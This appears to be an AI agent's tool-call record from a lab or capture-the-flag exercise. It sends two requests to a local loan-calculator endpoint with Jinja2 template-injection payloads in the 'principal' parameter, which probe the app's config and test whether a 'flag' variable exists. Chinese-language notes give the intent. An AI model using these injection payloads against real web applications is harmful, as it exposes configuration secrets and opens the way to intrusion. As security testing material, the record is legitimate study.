# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 测试%(KEY)s格式字典访问和is defined判定语法

## Params

```json
{"@action":"tool_compose","directly_call_tool_params":"[{\"url\":\"http://127.0.0.1:32848/total_loan_payments\",\"method\":\"GET\",\"query-params\":\"principal={%if 'False' in (('%(DEBUG)s') % config)%}{%print(1)%}{%endif%}{%print(7*7)%}\u0026payment=212.47\u0026term=60\",\"headers\":\"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI\",\"timeout\":10,\"redirect-times\":0,\"show-request\":\"no\"},{\"url\":\"http://127.0.0.1:32848/total_loan_payments\",\"method\":\"GET\",\"query-params\":\"principal={%if flag is defined%}{%print(1)%}{%endif%}{%print(7*7)%}\u0026payment=212.47\u0026term=60\",\"headers\":\"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI\",\"timeout\":10,\"redirect-times\":0,\"show-request\":\"no\"}]","human_readable_thought":"测试%(KEY)s格式字典访问和is defined判定语法","identifier":"test_format_access_and_is_defined","tool_compose_payload":"[{\"call_id\":\"n1\",\"tool_name\":\"do_http_request\",\"call_intent\":\"test_format_dict_access_DEBUG: 测试 %(DEBUG)s % config 是否能访问config值,如果'False'在结果中则输出149\",\"depends_on\":[]},{\"call_id\":\"n2\",\"tool_name\":\"do_http_request\",\"call_intent\":\"test_flag_is_defined: 测试flag变量是否在渲染上下文中定义\",\"depends_on\":[]}]"}
```

